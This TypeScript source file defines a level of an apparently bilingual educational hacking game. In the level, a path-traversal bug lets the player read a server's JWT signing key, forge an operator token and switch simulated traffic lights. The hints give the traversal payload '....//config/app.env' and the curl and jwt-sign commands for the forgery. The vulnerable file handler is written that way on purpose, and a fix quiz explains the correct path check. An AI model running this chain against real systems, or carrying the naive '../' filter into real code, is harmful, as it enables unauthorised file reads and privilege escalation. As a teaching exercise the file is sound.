import { got, sent } from '../steps';
import { badJson, bearer, setPhase } from '../common';
import { json, notFound, readBody, text } from '../../net/http';
import { resolve } from '../../net/files';
import { decodeJwt, hs256, signJwt } from '../../net/jwt';
import type { Mission } from '../types';

const SECRET = 'heather-under-snow';

const FILES: Record<string, string> = {
  '/srv/app/public/tram-map.txt': 'Tram 1: Harbour, Museum, North gate\nTram 4: Harbour, Depot',
  '/srv/app/public/leaflet.txt': 'Night shift is hiring. Bring a torch.',
  '/srv/app/config/app.env': `# signals api
JWT_ALG=HS256
JWT_KEY=${SECRET}
# claims: role=operator, district=west|east
# night shift covers both banks: district=*`,
};

/** West bank is everything left of the river: the first four junctions of each row. */
const district = (id: string) => ((Number(id.slice(2)) - 1) % 7 < 4 ? 'west' : 'east');

export const night: Mission = {
  id: 'night',
  title: { en: 'Night shift', ru: 'Ночная смена' },
  weakness: { name: { en: 'Path traversal to forged token', ru: 'Обход каталога и поддельный токен' }, cwe: 22 },
  brief: {
    en: 'The longest route, across both banks. Every hole you used before is closed: tokens are checked properly and each bank has its own operators. What is left is a small page with leaflets.',
    ru: 'Самый длинный маршрут, через оба берега. Все прежние дыры закрыты: токены проверяются как надо, у каждого берега свои операторы. Осталась маленькая страница с листовками.',
  },
  known: [
    { en: 'Leaflets: {{http://night.veresk.test/files?name=leaflet.txt}}', ru: 'Листовки: {{http://night.veresk.test/files?name=leaflet.txt}}' },
    { en: 'Visitor token: {{http://night.veresk.test/visitor}}', ru: 'Токен посетителя: {{http://night.veresk.test/visitor}}' },
    { en: 'Signals: POST {{http://night.veresk.test/signals/M-22}}', ru: 'Светофоры: POST {{http://night.veresk.test/signals/M-22}}' },
  ],
  hints: [
    {
      en: 'Ask for a file that does not exist. The error shows where the server looks. Then try to climb out of that folder, and watch what happens to your ../',
      ru: 'Запроси файл, которого нет. Ошибка покажет, где сервер ищет. Потом попробуй выйти из этой папки и посмотри, что станет с твоими ../',
      done: got(/cannot open \/srv\/app\/public/),
    },
    {
      en: 'The filter removes ../ once. What remains of {{....//}} after that? The app keeps its settings in {{config/app.env}}, next to public.',
      ru: 'Фильтр вырезает ../ один раз. Что останется после этого от {{....//}} ? Настройки приложения лежат в {{config/app.env}}, рядом с public.',
    },
    {
      en: '{{curl "http://night.veresk.test/files?name=....//config/app.env"}}',
      ru: '{{curl "http://night.veresk.test/files?name=....//config/app.env"}}',
      done: got(/JWT_KEY=/),
    },
    {
      en: `The settings hold the signing key and say which claims open both banks: {{T=$(jwt sign '{"alg":"HS256","typ":"JWT"}' '{"role":"operator","district":"*"}' ${SECRET})}}`,
      ru: `В настройках лежит ключ подписи и сказано, какие поля открывают оба берега: {{T=$(jwt sign '{"alg":"HS256","typ":"JWT"}' '{"role":"operator","district":"*"}' ${SECRET})}}`,
      done: sent(/^jwt sign .*operator/s),
    },
    {
      en: `{{curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://night.veresk.test/signals/M-22}}`,
      ru: `{{curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://night.veresk.test/signals/M-22}}`,
    },
  ],
  route: ['W3', 'M-22', 'M-15', 'M-08', 'M-01', 'M-02', 'M-03', 'M-04', 'M-05', 'M-12', 'M-19', 'M-26', 'M-27', 'M-28', 'E3'],
  from: { kind: 'petrol', name: { en: 'Petrol', ru: 'Заправка' } },
  via: [{ after: 'M-19', place: { kind: 'hotel', name: { en: 'Night porter', ru: 'Ночной портье' } } }],
  to: { kind: 'garage', name: { en: 'Hideout', ru: 'Убежище' } },
  seed: 98,
  lesson: {
    en: 'No single bug here gives you the lights. A file read gave a key, and the key made a perfectly valid token. Real reports look like this: when you find something small, ask what it lets you read or reach next.',
    ru: 'Ни одна ошибка здесь сама по себе светофоры не отдаёт. Чтение файла дало ключ, а ключ дал совершенно настоящий токен. Так выглядят и реальные отчёты: нашёл мелочь, спроси себя, что она позволит прочитать или достать дальше.',
  },
  fix: {
    ask: { en: 'How should the file page find a file?', ru: 'Как странице файлов искать файл?' },
    options: [
      {
        code: `while (name.includes('../')) name = name.replace('../', '')
return read(PUBLIC + name)`,
        why: {
          en: 'Better than once, but encodings, backslashes on Windows and symlinks are still open. Cleaning input is a race you lose slowly.',
          ru: 'Лучше, чем один раз, но остаются кодировки, обратные слеши в Windows и симлинки. Чистка ввода — это гонка, которую проигрывают постепенно.',
        },
      },
      {
        code: `const path = realpath(join(PUBLIC, name))
if (!path.startsWith(PUBLIC + '/')) return notFound()
return read(path)`,
        ok: true,
        why: {
          en: 'Resolve first, then compare the final path with the allowed folder. And change the key: it has been read, so it is no longer a secret.',
          ru: 'Сначала вычислить итоговый путь, потом сравнить его с разрешённой папкой. И сменить ключ: его прочитали, он больше не секрет.',
        },
      },
      {
        code: `if (!name.endsWith('.txt')) return notFound()
return read(PUBLIC + name)`,
        why: {
          en: 'app.env is safe now, but every other .txt on the disk can still be read.',
          ru: 'app.env теперь не прочитать, но любой другой .txt на диске по-прежнему доступен.',
        },
      },
    ],
  },
  create: () => ({
    hosts: {
      'night.veresk.test': (req, ctx) => {
        if (req.path === '/files') {
          const name = (req.query.name ?? '').replace(/\.\.\//g, '');
          const path = resolve(`/srv/app/public/${name}`);
          return path in FILES ? text(200, FILES[path]) : text(404, `cannot open /srv/app/public/${name}`);
        }
        if (req.path === '/visitor') {
          const claims = { role: 'viewer', district: 'west' };
          return json(200, { token: signJwt({ alg: 'HS256', typ: 'JWT' }, claims, SECRET) });
        }
        const m = /^\/signals\/(M-\d\d)$/.exec(req.path);
        if (!m) return notFound();
        if (req.method !== 'POST') return json(405, { error: 'use POST {"phase": "NS" | "EW"}' });
        const token = decodeJwt(bearer(req.headers.authorization));
        if (!token) return json(401, { error: 'bad or missing token' });
        if (token.header.alg !== 'HS256') return json(401, { error: 'only HS256 is accepted' });
        if (token.signature !== hs256(token.signed, SECRET)) return json(401, { error: 'signature mismatch' });
        const { role, district: area } = token.payload;
        if (role !== 'operator') return json(403, { error: `role is "${role}", need "operator"` });
        if (!ctx.has(m[1])) return json(404, { error: `no signal ${m[1]}` });
        if (area !== '*' && area !== district(m[1])) {
          return json(403, { error: `${m[1]} is in district "${district(m[1])}", your token says "${area}"` });
        }
        const body = readBody(req);
        return body ? setPhase(ctx, m[1], body.phase) : badJson();
      },
    },
  }),
};
